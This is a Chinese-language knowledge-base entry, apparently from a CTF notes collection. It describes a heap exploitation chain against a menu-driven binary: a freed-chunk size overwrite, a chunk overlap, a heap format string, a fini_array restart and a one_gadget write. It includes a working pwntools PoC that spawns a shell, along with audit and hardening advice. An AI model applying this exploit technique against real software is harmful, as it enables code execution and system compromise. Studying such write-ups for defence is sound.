---
id: binary-pwn-heap-chunk-extend-freed-order-overlap-format-string-fini-restart-onegadget
title: 订单合并菜单堆题：改大已释放块 size 令合并大分配与格式化字符串缓冲重叠，借复制别名把 format 串写进第三块缓冲，fini_array 重启泄 libc 后 one_gadget 写返回地址
type: scenario
domain: binary
path: binary/pwn/heap
technique: chunk-extend-freed-order-overlap-format-string-fini-restart-onegadget
tags:
- pwn
- heap
- chunk-extend
- unsorted-bin
- uaf
- format-string
- fini-array
- one-gadget
- ctf
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-14'
updated: '2026-12-14'
verification:
  verified_by: V1275
  verified_at: '2026-12-14T21:56:19+08:00'
  notes: 已对照原文核对：edit 不限长溢出改已释放订单块 size 0x91->0x151、submit malloc(0x140) 从 unsorted 取回重叠块、复制别名把 format 串写入第三块 dest、fini_array 改 main 重启、%31$p/%28$p 泄露、第二轮 one_gadget 写返回地址均与原文 exp 一致；无来源字段，路径 binary/pwn/heap 合法。未验证点：PoC 未在本机复跑，0x74/0x90 偏移按原文测算。
url: /docs/binary/pwn/heap/binary-pwn-heap-chunk-extend-freed-order-overlap-format-string-fini-restart-onegadget/
draft: false
kb_aliases:
- 订单合并堆重叠
- submit 复制别名控制 dest
- 堆上格式化字符串缓冲
- fini_array 回 main 二次利用
- 改大已释放块 size
- one_gadget 写 main 返回地址
---

## 一句话结论

菜单堆题同时存在“编辑读取不限长度”“删除后不置空”“`printf(dest)` 格式化字符串”三个问题时，可以先 `free` 订单 2，再用订单 1 的无限溢出把已释放订单 2 的 size 从 `0x91` 改成 `0x151`；`submit` 的 `malloc(0x140)` 从 unsorted bin 取回这个假 0x150 块，与订单 2、订单 3（dest 格式化字符串缓冲）重叠；`submit` 复制 “Order 2” 时其指针已指向刚写入的 “Order 1” 内容，形成复制别名，把 format 串精确送到 dest；第一轮用 `%13$hn` 把 `.fini_array[0]` 改成 main 并 `%p` 泄露 libc 与栈地址，第二轮用 `%hn` 把 main 返回地址改成 one_gadget。

## 原理

- **程序结构**：main 先 `malloc(0x80)` 三次，分别作为订单 1、订单 2、dest；`edit` 用 `fgetc` 循环读到 `\n` 为止、无长度上限（堆溢出）；`delete` 只 `free` 不置空（UAF）；`submit` 申请 `malloc(0x140)`，把 “Order 1:”+订单1内容+换行+“Order 2:”+订单2内容+换行拼进去，最后 `printf("%s", v5); printf(dest)`——dest 被当成格式串。
- **改大已释放块**：0x80 请求对应 0x90 chunk（用户区 0x80）。订单 1 用户区后面紧邻订单 2 的 chunk 头；`edit(1, payload)` 写 0x90 字节，偏移 0x88 处的 8 字节落在订单 2 的 size 字段，把 `0x91` 改成 `0x151`。此时订单 2 已在 unsorted bin 中，堆管理器只信 chunk 头里的 size。
- **大分配重叠**：`submit` 的 `malloc(0x140)` 请求 0x150 chunk，恰好匹配被改大的订单 2（0x151 去掉标志位），unsorted bin 直接把它整块返回；该块实际覆盖订单 2 与订单 3（dest）两个 0x90 chunk，于是写入 v5 的内容可以覆盖 dest。
- **复制别名**：订单 2 被释放后指针仍指向其用户区，而 v5 返回的正是同一地址。`submit` 先写 “Order 1:”+订单1内容+换行，再复制订单 2 时读到的就是刚刚写入的这段内容，于是最终布局为 “Order 1:”+F+`\n`+“Order 2:”+“Order 1:”+F+`\n`（F 为订单 1 字符串）。前 0x90 字节恰好是 “Order 1:”(9)+F(0x74)+`\n`(1)+“Order 2:”(9)+“Order 1:”(9)，从偏移 0x90 起第二次复制的 F 正好落到 dest 用户区，把格式化字符串写进原本只由程序写入固定提示语的缓冲。
- **非栈上指针**：main 用 `fgets(&s, 0x80, stdin)` 读菜单选择，发送 `5`+若干 `\x00`+地址，地址留在同一栈缓冲区里成为 printf 的参数槽。format 串在堆上、目标指针在栈上，所以用 `%13$hn`/`%14$hn` 引用这些栈槽写任意地址。
- **第一轮：重启与泄露**：`%<0xA39>c%13$hn` 把 `.fini_array[0]` 低 2 字节改成 main（原值高 2 字节不变，No PIE），程序退出时经 `.fini_array` 再次进入 main；同一轮 `%31$p` 泄露 `__libc_start_main+240`、`%28$p` 泄露栈上返回地址附近的指针，分别算出 libc base 与 main 返回地址。
- **第二轮：写返回地址**：再次 free 订单 2、溢出改 size、submit 重叠，用 `%13$hn`/`%14$hn` 把 one_gadget 的高低两个半字写到 main 返回地址；main 返回时执行 one_gadget。
- **边界**：`printf(dest)` 的格式化字符串漏洞是最终执行点；堆部分依赖 glibc 无 tcache 干扰（0x90/0x150 走 unsorted）与 `malloc` 直接信任 chunk 头 size；No PIE/No RELRO 使 `.fini_array` 可写且地址固定。新版 glibc 的 tcache、safe-linking、Full RELRO 会分别阻断对应环节。

## 触发条件

- 菜单堆题：`edit` 读取无长度上限、`delete` 后指针不置空、存在 `printf(用户可影响的缓冲)`。
- 程序自身会把固定前缀（如 “Order 1:”）与用户内容多次复制到新申请的堆块，且复制源指针与目标块可能重叠（UAF + 大分配重叠）。
- `.fini_array` 可写（No RELRO/Partial RELRO）且二进制无 PIE，能确定 main 与 `.fini_array` 地址。
- 能通过 `%p` 泄露 libc 与栈地址；有可用 one_gadget 或可写 ROP 链。

## 利用步骤

1. `delete(2)` 释放订单 2（0x90 进入 unsorted bin）。
2. `edit(1, fmt.ljust(0x74,'a').ljust(0x88,'\x00') + p64(0x151))`：订单 1 溢出把订单 2 的 size 改为 0x151。
3. `submit(p64(fini_array))`：菜单选择行同时携带 fini_array 指针（落在栈上参数槽）；`malloc(0x140)` 取回假 0x150 块，复制别名把 format 串（`%2651c%13$hnQ%31$pP%28$p`）写进 dest 并执行。
4. 读取 `Q` 后的 `__libc_start_main+240` 泄露、`P` 后的栈指针泄露，计算 libc base 与 main 返回地址。
5. 第二轮重复 `delete(2)`、`edit(1, ...p64(0x151))`；构造 `%<delta>c%13$hn%<delta2>c%14$hn`，`submit(p64(ret_addr+2)+p64(ret_addr))` 把 one_gadget 高低半字写到 main 返回地址。
6. main 返回/退出时执行 one_gadget 拿 shell。

## PoC

```python
from pwn import *
context(log_level='debug', arch='amd64')
p = process('./books')
elf = ELF('./books'); libc = ELF('./libc.so.6')

def edit(idx, content):
    p.sendlineafter(b":", str(idx).encode()); p.recvuntil(b"order:\n"); p.sendline(content)
def delete(idx):
    p.sendlineafter(b":", str(idx + 2).encode())
def submit(extra):
    p.sendline(b"5" + b"\x00"*7 + extra)

fini_array = 0x6011B8; main_addr = 0x400A39

# 第一轮：改 fini_array[0] 低 2 字节为 main，同时泄露 libc 与栈
delete(2)
fmt = "%{}c%{}$hnQ%{}$pP%{}$p".format(0xA39, 13, 31, 28)
payload = fmt.ljust(0x74, "a").ljust(0x88, "\x00") + p64(0x151)
edit(1, payload)
submit(p64(fini_array))
for _ in range(3): p.recvuntil(b"Q")
libc_base = int(p.recv(14), 16) - libc.sym['__libc_start_main'] - 240
ret_addr = int(p.recv(15)[1:], 16) - 0x1e8
one_gadget = libc_base + 0x45216

# 第二轮：把 one_gadget 写到 main 返回地址
delete(2)
part1, part2 = (one_gadget >> 16) & 0xffff, one_gadget & 0xffff
part = sorted([(part1, p64(ret_addr + 2)), (part2, p64(ret_addr))])
fmstr = "%{}c%{}$hn".format(part[0][0], 13) + "%{}c%{}$hn".format(part[1][0] - part[0][0], 14)
payload = fmstr.ljust(0x74, "a").ljust(0x88, "\x00") + p64(0x151)
edit(1, payload)
submit(b"".join(x[1] for x in part))
p.interactive()
```

## 变体与关联

- **非栈上格式化字符串通用写法**：[[binary-pwn-format-string-non-stack-fini-array-loop-write]]（fini_array 多轮重启 + 参数链逐轮 `%hn` 写返回地址）；一次写双目标见 [[binary-pwn-format-string-single-shot-fini-array-restart-got-system-plt]]。
- **改已释放块 size 的同类原语**：[[binary-pwn-heap-chunk-extend-size-overlap-unsorted-leak-fastbin-malloc-hook]]（改相邻 chunk size 后 free 造重叠）、[[binary-pwn-heap-glibc223-offbyone-size-extend-overlap-metadata-ptr-freehook]]（元数据指针劫持）。
- **变体方向**：不一定要格式化字符串收尾，也可把重叠块用于改写函数指针/GOT；dest 在栈上时退化为常规格式化字符串利用；有 tcache 的版本需先填满对应 bin 才能让大块进 unsorted。
- **防护边界**：`printf("%s", dest)` 修复格式化字符串、edit 限长、delete 置空任一环节都会断链；Full RELRO 阻止 `.fini_array` 改写，PIE 使地址需要额外泄露。

## 检测与防御

- **代码审计**：搜索 `printf(buf)` 直接把可写缓冲当格式串、`fgetc`/`read` 无上限循环、`free` 后未置空；检查“固定前缀 + 用户内容”多次拼接的复制逻辑是否可能源/目标重叠。
- **程序侧**：所有格式化输出改为 `printf("%s", buf)`；编辑按分配大小限长；删除后置空指针并在使用前校验；拼接前检查源指针是否仍有效。
- **加固**：Full RELRO + PIE 阻断 `.fini_array` 改写与地址预测；升级 glibc 启用 tcache/safe-linking；编译 `-Wformat-security -D_FORTIFY_SOURCE=2`；运行期监控 `.fini_array`/GOT 改写与异常超长输出。
